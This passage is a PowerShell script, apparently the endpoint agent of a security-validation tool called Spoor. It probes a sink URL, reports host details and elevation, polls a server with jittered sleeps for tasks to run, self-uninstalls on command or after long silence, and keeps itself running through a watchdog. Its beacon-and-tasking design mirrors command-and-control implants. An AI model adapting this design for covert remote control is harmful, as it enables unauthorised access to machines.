    $token = (New-SpoorNonce).Substring(0, 16)
    $url = $script:SpoorConfig.sink_url.TrimEnd('/') + '/preflight/' + $token
    $probe = @{ token = $token; result = 'ok'; detail = '' }
    $saved = $ProgressPreference
    try {
        $ProgressPreference = 'SilentlyContinue'
        $r = Invoke-WebRequest -Uri $url -UseBasicParsing -TimeoutSec 10
        $probe.detail = 'HTTP ' + [int]$r.StatusCode
    } catch {
        $probe.result = ConvertTo-SpoorProbeResult $_.Exception
        $probe.detail = [string]$_.Exception.Message
        if ($probe.detail.Length -gt 200) { $probe.detail = $probe.detail.Substring(0, 200) }
    } finally {
        $ProgressPreference = $saved
    }
    $probe
}

function Test-SpoorControl($Response) {
    # $true if Spoor told this agent to go away: uninstall itself (UI "Uninstall agent"), or
    # just stop (replaced by a newer install on this machine, which owns the task now).
    $control = if ($Response.Data.PSObject.Properties['control']) { [string]$Response.Data.control } else { '' }
    if ($control -ceq 'uninstall') {
        Invoke-SpoorSelfUninstall 'requested by Spoor'
        return $true
    }
    if ($Response.Status -eq 410 -or $control -ceq 'stop') {
        Write-SpoorLog 'Spoor says this agent was replaced; stopping'
        return $true
    }
    $false
}

function Invoke-SpoorCheckin {
    # Report health and logging posture; Spoor answers with the current poll settings.
    $payload = @{
        hostname   = $env:COMPUTERNAME
        ip         = Get-SpoorLocalIp $script:SpoorConfig.url
        os         = Get-SpoorOsName
        elevated   = [bool](Test-SpoorElevated)
        latency_ms = $script:SpoorLastRttMs
        posture    = Get-SpoorPosture
        sink_probe = Test-SpoorSinkPath
    }
    $r = Invoke-SpoorSigned '/agent/v1/checkin' $payload
    Set-SpoorLastContact (Get-SpoorNow)
    if (Test-SpoorControl $r) { return 'stop' }
    if ($r.Data.PSObject.Properties['config']) {
        foreach ($k in 'poll_min', 'poll_max', 'expiry_days') {
            if ($r.Data.config.PSObject.Properties[$k]) { $script:SpoorConfig.$k = $r.Data.config.$k }
        }
    }
    if ($r.Data.PSObject.Properties['checkin_s']) { $script:SpoorCheckinEvery = [Math]::Max(60, [int]$r.Data.checkin_s) }
    $script:SpoorNextCheckin = (Get-SpoorNow) + $script:SpoorCheckinEvery
    'ok'
}

function Invoke-SpoorPoll {
    # One poll. Returns 'stop', 'more' (poll again now) or 'idle'.
    $r = Invoke-SpoorSigned '/agent/v1/poll' @{}
    Set-SpoorLastContact (Get-SpoorNow)
    if (Test-SpoorControl $r) { return 'stop' }
    if ($r.Data.PSObject.Properties['held']) { Write-SpoorLog "Spoor is holding steps: $($r.Data.held)" }
    foreach ($task in @($r.Data.tasks)) { if ($task) { Invoke-SpoorTask $task } }
    if ($r.Data.more) { return 'more' }
    'idle'
}

function Start-SpoorAgent([switch] $Once) {
    Read-SpoorConfig
    $script:SpoorAllowlist = ConvertTo-SpoorAllowlist $SpoorAllowlistJson
    $script:SpoorLastWrite = 0
    $script:SpoorTaskCount = 0
    $script:SpoorLastRttMs = $null
    $script:SpoorCheckinEvery = 600
    $script:SpoorNextCheckin = 0     # check in right away
    Write-SpoorLog "agent $SpoorAgentVersion starting as $(Get-SpoorAccountName)"
    while ($true) {
        $state = 'idle'
        try {
            if ((Get-SpoorNow) -ge $script:SpoorNextCheckin) { $state = Invoke-SpoorCheckin }
            if ($state -ne 'stop') { $state = Invoke-SpoorPoll }
        } catch {
            Write-SpoorLog "poll failed: $($_.Exception.Message)"
            $script:SpoorNextCheckin = [Math]::Min($script:SpoorNextCheckin, (Get-SpoorNow) + 60)
            $expiry = [double]$script:SpoorConfig.expiry_days * 86400
            if ((Get-SpoorNow) - (Get-SpoorLastContact) -gt $expiry) {
                Invoke-SpoorSelfUninstall "no contact with Spoor for $($script:SpoorConfig.expiry_days) days"
                return
            }
        }
        if ($Once) { Write-Output "poll: $state, steps run: $($script:SpoorTaskCount)"; return }
        if ($state -eq 'stop') { return }
        if ($state -ne 'more') {
            Start-Sleep -Seconds (Get-Random -Minimum ([int]$script:SpoorConfig.poll_min) -Maximum ([int]$script:SpoorConfig.poll_max + 1))
        }
    }
}

if (-not $NoMain) {
    if ($Action -eq 'once') { Start-SpoorAgent -Once; return }
    # Start-SpoorAgent returns when Spoor says stop (or after self-uninstalling). Anything it
    # throws (a missing or unreadable agent.json, say) is logged and retried a minute later;
    # the scheduled task's 5-minute watchdog covers the process itself dying.
    while ($true) {
        try { Start-SpoorAgent; break }
        catch { Write-SpoorLog "agent error, restarting in 60 s: $($_.Exception.Message)" }
        Start-Sleep -Seconds 60
    }
}
